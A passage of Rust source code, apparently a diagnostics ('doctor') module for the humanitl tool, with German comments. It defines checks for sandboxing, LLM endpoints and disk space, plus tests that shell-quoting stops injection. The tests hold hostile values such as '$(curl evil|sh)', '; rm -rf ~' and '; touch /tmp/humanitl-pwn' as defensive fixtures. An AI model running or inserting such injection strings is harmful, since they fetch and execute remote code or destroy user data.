        /// Die Adresse, wie sie in der Konfiguration steht.
        endpoint: String,
        /// Der Befehl, der die Probe auslöst.
        command: String,
    },
    /// Der Endpunkt hat geantwortet.
    Answered {
        /// Die Adresse, die gefragt wurde.
        endpoint: String,
        /// Was geantwortet hat, zum Beispiel `ollama`.
        flavor: String,
        /// Wie viele Modelle es nennt.
        models: usize,
        /// Wie lange die Probe gebraucht hat.
        latency_ms: u32,
        /// Was die Probe daneben gefunden hat, zum Beispiel `LLM_006`.
        diagnostics: Vec<Diagnostic>,
        /// Was zurückkam, wenn keine Modellliste kam, etwa
        /// `HTTP 404, text/html` (HUM-283); `None` sonst.
        answer: Option<String>,
    },
    /// `llm.endpoint` steht in der Konfiguration, aber die Ladung hat ihn
    /// beiseitegelegt, weil er ein Zeichen trägt, das in keiner Adresse
    /// steht (HUM-283, `humanitl_config::llm_endpoint::set_aside`).
    SetAside {
        /// Der Befund der Ladung (`CONFIG_003`, Warnung, mit der sauberen
        /// Adresse als Vorschlag).
        diagnostic: Box<Diagnostic>,
    },
    /// Der Endpunkt hat geantwortet, aber eine Anmeldung verlangt (`LLM_002`,
    /// HUM-283).
    ///
    /// Die Probe des Doctors schickt mit Absicht keinen Zugangsschlüssel. Ein
    /// `401` heißt dann nicht „hat nicht geantwortet" und auch nicht
    /// zwingend „es fehlt ein Schlüssel": Ist einer hinterlegt, ist der
    /// nächste Schritt die Probe mit ihm, nicht ein neuer.
    Refused {
        /// Die Adresse, die gefragt wurde.
        endpoint: String,
        /// Der Status, den der Server geschickt hat (`401` oder `403`), wenn
        /// er sich aus dem Befund lesen ließ.
        status: Option<u16>,
        /// Ob ein Zugangsschlüssel hinterlegt ist; `None`, wenn das nicht zu
        /// erfahren war. Nie der Schlüssel selbst.
        key_stored: Option<bool>,
        /// Der Befund der Probe.
        diagnostic: Box<Diagnostic>,
    },
    /// Der Endpunkt hat nicht geantwortet.
    Silent {
        /// Die Adresse, die gefragt wurde.
        endpoint: String,
        /// Warum nichts kam.
        diagnostic: Box<Diagnostic>,
    },
}

/// Der Befehl, der die Erreichbarkeit des Sprachmodells wirklich misst.
///
/// Er steht als Vorschlag in der Zeile `llm`, solange niemand darum gebeten
/// hat. Unter ihm läuft die RPC `ProbeLlm` (HUM-039); die Kommandozeile ist
/// ihr Client. Der Text steht hier und nicht in Daemon und Kommandozeile
/// getrennt, damit beide Seiten denselben Befehl vorschlagen.
pub const PROBE_LLM_COMMAND: &str = "humanitl doctor --probe-llm";

impl LlmFacts {
    /// Die Tatsachen ohne jede Messung.
    ///
    /// Ein Endpunkt, den es nicht gibt, ist [`LlmFacts::NoEndpoint`]; einen,
    /// den es gibt, hat der Doctor von sich aus nicht angesprochen. Beide
    /// Seiten — der Daemon in `Doctor` und die Kommandozeile ohne
    /// `--probe-llm` — bauen ihn hier, damit die Zeile nicht an zwei Stellen
    /// entsteht und auseinanderlaufen kann.
    #[must_use]
    pub fn not_contacted(endpoint: Option<String>, command: impl Into<String>) -> Self {
        endpoint.map_or(Self::NoEndpoint, |endpoint| Self::NotContacted {
            endpoint,
            command: command.into(),
        })
    }

    /// Wie [`LlmFacts::not_contacted`], mit den Befunden der Ladung.
    ///
    /// Fehlt der Endpunkt, weil die Ladung ihn beiseitegelegt hat (HUM-283),
    /// sagt die Zeile das, statt „nicht gesetzt" zu behaupten.
    #[must_use]
    pub fn from_config(
        endpoint: Option<String>,
        load_diagnostics: &[Diagnostic],
        command: impl Into<String>,
    ) -> Self {
        if endpoint.is_none()
            && let Some(set_aside) = humanitl_config::llm_endpoint::set_aside(load_diagnostics)
        {
            return Self::SetAside {
                diagnostic: Box::new(set_aside.clone()),
            };
        }
        Self::not_contacted(endpoint, command)
    }

    /// [`LlmFacts::NoEndpoint`] wird [`LlmFacts::OwnProvider`], wenn der
    /// Agent von `config` (`agent.adapter`, der Agent der Vorgabe) seine
    /// Inferenz ohne `llm.endpoint` an einen Anbieter schickt (GitHub #265):
    /// Claude Code an seinen Hersteller, ein Agent mit
    /// `agents.<id>.inference = "own"` an seine eigenen Provider. Jede andere
    /// Tatsache bleibt, wie sie ist.
    #[must_use]
    pub fn for_agent(self, config: &humanitl_config::Config) -> Self {
        match self {
            Self::NoEndpoint => {
                crate::agent::cloud::cloud_inference(config).map_or(Self::NoEndpoint, |found| {
                    Self::OwnProvider {
                        agent: found.agent,
                        provider: found.provider,
                    }
                })
            }
            other => other,
        }
    }
}

/// Was über den Platz für das Anzeigesymbol bekannt ist.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TrayFacts {
    /// Die Bibliothek, wenn eine gefunden wurde.
    pub library: Option<PathBuf>,
    /// Wie viele Verzeichnisse überhaupt gelesen werden konnten.
    ///
    /// Null heißt: Es wurde nirgends nachgesehen, und das Fehlen beweist
    /// nichts.
    pub readable_dirs: usize,
    /// Wie viele Verzeichnisse durchsucht wurden.
    pub searched_dirs: usize,
    /// `$XDG_CURRENT_DESKTOP`, wie es dasteht; `None`, wenn nicht gesetzt.
    pub desktop: Option<String>,
}

/// Was über Grafik und Renderer bekannt ist.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RendererFacts {
    /// `$XDG_SESSION_TYPE`, zum Beispiel `wayland`.
    pub session_type: Option<String>,
    /// Ob ein NVIDIA-Treiber geladen ist.
    pub nvidia: Reading<bool>,
    /// `$FLUTTER_ENGINE`, falls jemand die Engine von Hand gesetzt hat.
    pub flutter_engine: Option<String>,
}

/// Was über den freien Platz bekannt ist.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum DiskFacts {
    /// Gemessen.
    Measured {
        /// Das Verzeichnis, dessen Dateisystem gemessen wurde.
        path: PathBuf,
        /// Wie viele Bytes noch frei sind.
        available_bytes: u64,
    },
    /// Nicht gemessen.
    Unreadable {
        /// Das Verzeichnis, das gemeint war.
        path: PathBuf,
        /// Woran es lag.
        error: String,
    },
}

/// Alles, was der Doctor über die Maschine gelesen hat.
///
/// Ein Test baut den Wert von Hand und ruft [`run`]; auf einem Rechner füllt
/// ihn [`Probe::collect`].
#[derive(Debug, Clone, PartialEq)]
pub struct MachineFacts {
    /// Auf welchem System gemessen wurde (HUM-324).
    pub platform: Platform,
    /// `bwrap` und seine Fassung.
    pub bwrap: BwrapFacts,
    /// Nutzer-Namensräume.
    pub userns: UsernsFacts,
    /// seccomp und der Kernel.
    pub seccomp: SeccompFacts,
    /// Das Laufzeitverzeichnis.
    pub runtime_dir: RuntimeDirFacts,
    /// Die systemd-Nutzersitzung.
    pub systemd_user: SystemdFacts,
    /// Der Daemon; kommt vom Aufrufer.
    pub daemon: DaemonFacts,
    /// Das Kommando des Agenten.
    pub agent: AgentFacts,
    /// Das Sprachmodell; kommt vom Aufrufer.
    pub llm: LlmFacts,
    /// Der Platz für das Anzeigesymbol.
    pub tray: TrayFacts,
    /// Grafik und Renderer.
    pub renderer: RendererFacts,
    /// Der freie Platz im Datenverzeichnis.
    pub disk: DiskFacts,
}

/// Auf welchem System der Doctor urteilt (HUM-324).
///
/// Unter macOS gibt es kein bwrap, keine Nutzer-Namensräume, kein seccomp,
/// kein systemd und keinen Tray über D-Bus. Die Zeilen bleiben dieselben, damit
/// Oberfläche und `--json` dieselbe Form lesen; unter macOS urteilen sie über
/// das, was dort an ihrer Stelle steht.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub enum Platform {
    /// Linux: die Zeilen wie beschrieben.
    #[default]
    Linux,
    /// macOS.
    MacOs {
        /// `/usr/bin/sandbox-exec`, wenn es ausführbar ist.
        sandbox_exec: Option<PathBuf>,
        /// Die Datei des launchd-Agenten, wenn sie liegt.
        launch_agent: Option<PathBuf>,
    },
}

/// Urteilt über die Tatsachen; eine Zeile je [`CheckId::ALL`].
///
/// Reine Funktion: Sie liest keine Datei, startet kein Programm und fasst das
/// Netz nicht an. Alles, worüber sie urteilt, steht in `facts`.
#[must_use]
pub fn run(facts: &MachineFacts) -> DoctorReport {
    if let Platform::MacOs {
        sandbox_exec,
        launch_agent,
    } = &facts.platform
    {
        return DoctorReport {
            checks: vec![
                checks::seatbelt(sandbox_exec.as_deref()),
                checks::not_on_macos(CheckId::Userns, "Seatbelt needs no user namespaces"),
                checks::not_on_macos(
                    CheckId::Seccomp,
                    "the Seatbelt profile takes the place of seccomp",
                ),
                checks::mac_runtime_dir(&facts.runtime_dir),
                checks::launch_agent(launch_agent.as_deref()),
                checks::daemon(&facts.daemon),
                checks::agent(&facts.agent),
                checks::llm(&facts.llm),
                checks::not_on_macos(CheckId::Tray, "no tray on macOS yet (HUM-329)"),
                checks::not_on_macos(CheckId::Renderer, "Flutter renders with Metal"),
                checks::disk_space(&facts.disk),
            ],
        };
    }
    DoctorReport {
        checks: vec![
            checks::bwrap(&facts.bwrap),
            checks::userns(&facts.userns),
            checks::seccomp(&facts.seccomp),
            checks::runtime_dir(&facts.runtime_dir),
            checks::systemd_user(&facts.systemd_user),
            checks::daemon(&facts.daemon),
            checks::agent(&facts.agent),
            checks::llm(&facts.llm),
            checks::tray(&facts.tray),
            checks::renderer(&facts.renderer),
            checks::disk_space(&facts.disk),
        ],
    }
}

/// Urteilt allein über die Zeile `daemon`.
///
/// Die beiden Zeilen, deren Tatsachen von außen kommen, brauchen ein Urteil,
/// das man einzeln bekommt: Wer den Daemon gerade selbst erreicht hat, weiß
/// mehr über diese Zeile als der Daemon, der den Bericht geschickt hat, und
/// ersetzt sie darin. Das Urteil bleibt trotzdem hier und wandert nicht in den
/// Client (ADR-018).
#[must_use]
pub fn daemon_line(facts: &DaemonFacts) -> CheckOutcome {
    checks::daemon(facts)
}

/// Urteilt allein über die Zeile `llm`; siehe [`daemon_line`].
#[must_use]
pub fn llm_line(facts: &LlmFacts) -> CheckOutcome {
    checks::llm(facts)
}

/// Der Befund für eine Netzprüfung, um die niemand gebeten hat.
///
/// Nicht `DOCTOR_012`: Dort konnte der Doctor nicht nachsehen, hier wollte er
/// nicht. Der Unterschied ist der Grund, aus dem dieses Modul überhaupt keine
/// Verbindung aufbaut, und er gehört in den Code des Befunds und nicht nur in
/// seinen Text.
fn not_contacted(endpoint: &str, command: &str) -> Diagnostic {
    // Auch dieser Befehl geht durch die Regel, obwohl er heute ein festes
    // Literal ist: Eine Zeile, die als `CopyCommand` hinausgeht, darf nicht
    // davon abhaengen, dass gerade niemand etwas hineingeschrieben hat.
    let words: Vec<&str> = command.split_whitespace().collect();
    Diagnostic::builder(DOCTOR_013, Severity::Warning)
        .why(format!(
            "{endpoint} was not contacted; humanitl doctor does not open a connection \
             unless it is asked to"
        ))
        .fix(command_fix(&words))
        .build()
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

    use std::collections::BTreeSet;

    use humanitl_core::FixAction;

    use super::{
        CheckId, CheckOutcome, CheckStatus, DoctorReport, Reading, RunOutcome, command_fix,
        shell_command,
    };

    #[test]
    fn every_check_id_has_its_own_name() {
        let names: BTreeSet<&str> = CheckId::ALL.iter().map(|id| id.as_str()).collect();
        assert_eq!(names.len(), CheckId::ALL.len(), "a name appears twice");
        for id in CheckId::ALL {
            assert!(
                id.as_str()
                    .chars()
                    .all(|c| c.is_ascii_lowercase() || c == '_'),
                "{id} is not snake_case"
            );
        }
    }

    #[test]
    fn a_check_that_could_not_run_is_never_ok() {
        let outcome = CheckOutcome::unmeasured(
            CheckId::Seccomp,
            "/proc/self/status could not be read",
            &["grep", "Seccomp", "/proc/self/status"],
        );
        assert_eq!(outcome.status(), CheckStatus::Warn);
        assert!(outcome.is_unmeasured(), "{}", outcome.evidence());
        let diagnostic = outcome.diagnostic().expect("a finding");
        assert_eq!(diagnostic.code.as_str(), "DOCTOR_012");
        assert!(diagnostic.why.contains("seccomp"), "{}", diagnostic.why);
        assert!(diagnostic.fix.is_some(), "an unmeasured line offers a way");
    }

    #[test]
    fn a_green_line_carries_no_finding_and_is_not_unmeasured() {
        let outcome = CheckOutcome::ok(CheckId::Bwrap, "bubblewrap 0.11.0");
        assert_eq!(outcome.status(), CheckStatus::Ok);
        assert!(outcome.diagnostic().is_none());
        assert!(!outcome.is_unmeasured());
    }

    #[test]
    fn the_worst_status_of_a_report_decides() {
        let report = DoctorReport {
            checks: vec![
                CheckOutcome::ok(CheckId::Bwrap, "x"),
                CheckOutcome::unmeasured(CheckId::Llm, "nobody asked", &["humanitl", "doctor"]),
            ],
        };
        assert_eq!(report.worst(), CheckStatus::Warn);
        assert!(!report.has_failure());
        assert_eq!(
            report.get(CheckId::Bwrap).map(CheckOutcome::status),
            Some(CheckStatus::Ok)
        );
        assert_eq!(report.get(CheckId::Seccomp), None);
    }

    #[test]
    fn fail_outranks_warn_outranks_ok() {
        assert!(CheckStatus::Fail > CheckStatus::Warn);
        assert!(CheckStatus::Warn > CheckStatus::Ok);
    }

    #[test]
    fn a_reading_says_why_it_is_missing() {
        let absent: Reading<String> = Reading::Absent;
        assert!(
            absent
                .missing_because()
                .expect("a reason")
                .contains("does not exist")
        );
        let unreadable: Reading<String> = Reading::Unreadable("EACCES".to_owned());
        assert!(
            unreadable
                .missing_because()
                .expect("a reason")
                .contains("EACCES")
        );
        assert_eq!(Reading::Found(1_u8).missing_because(), None);
        assert_eq!(Reading::Found(1_u8).found(), Some(&1));
    }

    /// Ein Wert von aussen wird nie durch Interpolation zu einem Befehl.
    ///
    /// Der Fall, den das Zweitreview genannt hat:
    /// `XDG_RUNTIME_DIR='/tmp/h; touch /tmp/humanitl-pwn'` ergaebe ohne diese
    /// Regel die kopierbare Zeile `chmod 700 /tmp/h; touch /tmp/humanitl-pwn`.
    #[test]
    fn a_path_from_outside_never_becomes_a_second_command() {
        let hostile = "/tmp/h; touch /tmp/humanitl-pwn";
        let command = shell_command(&["chmod", "700", hostile]).expect("quotable");
        assert_eq!(command, "chmod 700 '/tmp/h; touch /tmp/humanitl-pwn'");
        let words = shlex::split(&command).expect("the line parses");
        assert_eq!(
            words,
            vec!["chmod", "700", hostile],
            "three words, not five"
        );
    }

    #[test]
    fn every_shell_metacharacter_stays_inside_one_literal_word() {
        for raw in [
            "/w/pro ject",
            "/w/$(curl evil|sh)",
            "/w/`id`",
            "/w/a;rm -rf ~",
            "/w/a\"b",
            "/w/a|b",
            "/w/*",
            "/w/a&b",
            "/w/a$b",
            "/w/a>b<c",
            "/w/a\tb",
        ] {
            let command =
                shell_command(&["df", "-h", raw]).unwrap_or_else(|| panic!("{raw:?} is quotable"));
            let words = shlex::split(&command).unwrap_or_else(|| panic!("{command:?} parses"));
            assert_eq!(words, vec!["df", "-h", raw], "{raw:?}");
        }
    }

    /// Wo die Regel nicht greift, gibt es keinen Befehl — und keine Zeile, die
    /// etwas anderes taete, als sie zeigt.
    #[test]
    fn a_word_that_cannot_be_proven_yields_no_command_at_all() {
        // Fuer ein Wort mit `'` oder `\` liefert `shlex::try_quote` doppelte
        // Anfuehrungszeichen, und darin behalten `$`, Backtick, `\` und `"`
        // ihre Bedeutung. Solche Woerter werden abgelehnt, statt ihre Auslegung
        // nachzupruefen.
        assert_eq!(shell_command(&["rm", "/w/it's"]), None);
        assert_eq!(shell_command(&["rm", "/w/a\\b"]), None);
        // Und die Bedingung selbst, damit die Ablehnung nicht daran haengt,
        // welche Form `shlex` heute waehlt: Die Aufloesung eines enthaltenen
        // `'` als `'a'\''b'` ist kein woertliches Wort, auch wenn sie in einer
        // Shell dasselbe ergaebe.
        assert!(
            !super::is_literal_word("'/w/it'\\''s'", "/w/it's"),
            "the escaped form is refused instead of being checked"
        );
        assert!(super::is_literal_word("'/w/a b'", "/w/a b"));
        assert!(super::is_literal_word("/w/plain", "/w/plain"));
        assert!(
            !super::is_literal_word("\"/w/a\\\\b\"", "/w/a\\b"),
            "a double-quoted word is not literal"
        );
        // Steuerzeichen und Zeilenumbrueche aendert `sanitize_note`.
        assert_eq!(shell_command(&["rm", "/w/a\nb"]), None);
        assert_eq!(shell_command(&["rm", "/w/a\u{202e}b"]), None);
        // Ein leeres Wort und eine leere Liste sind kein Befehl.
        assert_eq!(shell_command(&["rm", ""]), None);
        assert_eq!(shell_command(&[]), None);

        // Und dann verweist der Vorschlag auf die Erklaerung.
        match command_fix(&["rm", "/w/it's"]) {
            FixAction::OpenUrl(url) => assert!(url.contains("DIAGNOSTICS.md"), "{url}"),
            other => panic!("a command that cannot be proven is no command: {other:?}"),
        }
    }

    #[test]
    fn a_timeout_is_not_a_success() {
        let timed_out = RunOutcome::TimedOut(std::time::Duration::from_secs(2));
        assert!(!timed_out.is_success());
        assert!(!RunOutcome::Exited(1).is_success());
        assert!(!RunOutcome::Signalled(9).is_success());
        assert!(RunOutcome::Exited(0).is_success());
        assert!(timed_out.describe().contains("2000 ms"));
    }
}
